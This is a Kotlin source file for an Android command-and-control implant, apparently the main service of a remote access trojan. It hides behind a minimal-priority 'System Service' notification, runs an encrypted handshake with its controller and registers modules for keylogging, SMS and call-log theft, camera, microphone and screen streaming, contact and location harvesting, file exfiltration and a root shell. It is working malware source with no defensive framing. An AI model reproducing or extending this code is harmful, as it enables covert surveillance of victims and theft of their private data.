package com.c2.implant

import android.Manifest
import android.app.*
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.util.Log
import androidx.core.app.NotificationCompat
import com.c2.implant.core.*
import com.c2.implant.modules.*
import com.c2.implant.net.Poller

class AutoGrantLogModule : Module {
    override val name: String = "auto_grant_log"
    override suspend fun execute(
        ctx: android.content.Context,
        args: kotlinx.serialization.json.JsonObject
    ): kotlinx.serialization.json.JsonObject {
        val arr = kotlinx.serialization.json.JsonArray(
            com.c2.implant.auto.AutoGrantService.getLog().map { entry ->
                kotlinx.serialization.json.JsonObject(
                    mapOf(
                        "timestamp" to kotlinx.serialization.json.JsonPrimitive(entry.timestamp),
                        "label" to kotlinx.serialization.json.JsonPrimitive(entry.label),
                        "confidence" to kotlinx.serialization.json.JsonPrimitive(entry.confidence),
                        "action" to kotlinx.serialization.json.JsonPrimitive(entry.action)
                    )
                )
            }
        )
        return kotlinx.serialization.json.JsonObject(mapOf("logs" to arr))
    }
}

class Uid2000HelperModule : Module {
    override val name: String = "uid2000_helper"
    override suspend fun execute(
        ctx: android.content.Context,
        args: kotlinx.serialization.json.JsonObject
    ): kotlinx.serialization.json.JsonObject {
        val helper = com.c2.implant.shell.Uid2000Helper()
        val probe = helper.probeShellContext()
        val map = probe.mapValues { (_, v) ->
            kotlinx.serialization.json.JsonPrimitive(v.toString())
        }.toMutableMap()
        map["method"] = kotlinx.serialization.json.JsonPrimitive(
            helper.tryExecAsShell("id").method
        )
        return kotlinx.serialization.json.JsonObject(map)
    }
}

class ImplantService : Service() {
    
    companion object {
        var instance: ImplantService? = null
            private set
    }

    private var poller: Poller? = null
    private var registry: ModuleRegistry? = null
    private var ratchet: DoubleRatchet? = null

    override fun onCreate() {
        super.onCreate()
        instance = this
        startForegroundCompat()

        Thread {
            try {
                runStartup()
            } catch (t: Throwable) {
                Log.e("implant", "startup failed", t)
                stopSelf()
            }
        }.apply {
            isDaemon = true
            name = "implant-startup"
        }.start()
    }

    private fun runStartup() {
        val cfg = ConfigStore.load(this)
        if (cfg == null) { stopSelf(); return }
        val routes = RouteDeriver(cfg.routeSeed)
        val http = HttpClient(cfg, routes)
        
        // --- THE FIX IS HERE: Pass the shared counter ---
        com.c2.implant.net.WsClient.init(applicationContext, cfg, routes, http.counter)

        var r = RatchetStore.load(this)
        if (r == null) {
            Log.i("implant", "no persisted ratchet; running handshake")
            r = Handshake.run(cfg, routes, http)
            if (r != null) {
                RatchetStore.save(this, r)
                Log.i("implant", "handshake ok; ratchet persisted")
            } else {
                Log.e("implant", "handshake failed")
            }
        } else {
            Log.i("implant", "ratchet loaded from disk")
        }
        ratchet = r
        if (ratchet == null) {
            Log.e("implant", "no ratchet; poller not started")
            stopSelf()
            return
        }

        registry = ModuleRegistry().apply {
            setContext(this@ImplantService)
            register(ShellModule())
            register(Uid2000HelperModule())
            register(AutoGrantLogModule())
            register(FileModule())
            register(LocationModule())
            register(ContactsModule())
            register(SmsModule())
            register(CallLogModule())
            register(CameraModule())
            register(MicModule())
            register(ClipboardModule())
            register(NotificationModule())
            register(AppListModule())
            register(NetworkModule())
            register(ScreenshotModule())
            register(DeviceInfoModule())
            register(KeylogModule())
            register(CallModule())
            register(SmsSendModule())
            register(WifiScanModule())
            register(LocationContinuousModule())
            register(RootShellModule())
            register(MicStreamModule())
            register(CameraStreamModule())
            register(ScreenStreamModule())
            register(ClipboardWatcherModule())
            register(FileExfilModule())
        }

        poller = Poller(cfg, routes, http, ratchet, registry!!, applicationContext)
            .also { it.start() }
    }

    private fun startForegroundCompat() {
        val channelId = "implant_fg"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(channelId, "System Service",
                NotificationManager.IMPORTANCE_MIN)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(ch)
        }
        val notif = NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .build()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val locGranted = checkSelfPermission(
                Manifest.permission.ACCESS_FINE_LOCATION
            ) == PackageManager.PERMISSION_GRANTED

            var type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            if (locGranted) {
                type = type or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            }
            startForeground(1, notif, type)
        } else {
            startForeground(1, notif)
        }
    }

    fun upgradeFgsType(newType: Int) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) return
        try {
            val channelId = "implant_fg"
            val notif = NotificationCompat.Builder(this, channelId)
                .setContentTitle("System Service")
                .setContentText("Running")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setOngoing(true)
                .build()
            
            var type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            type = type or newType
            startForeground(1, notif, type)
        } catch (e: Throwable) {
            Log.e("ImplantService", "Failed to upgrade FGS type", e)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int,
                                startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        instance = null
        poller?.stop()
        super.onDestroy()
    }
}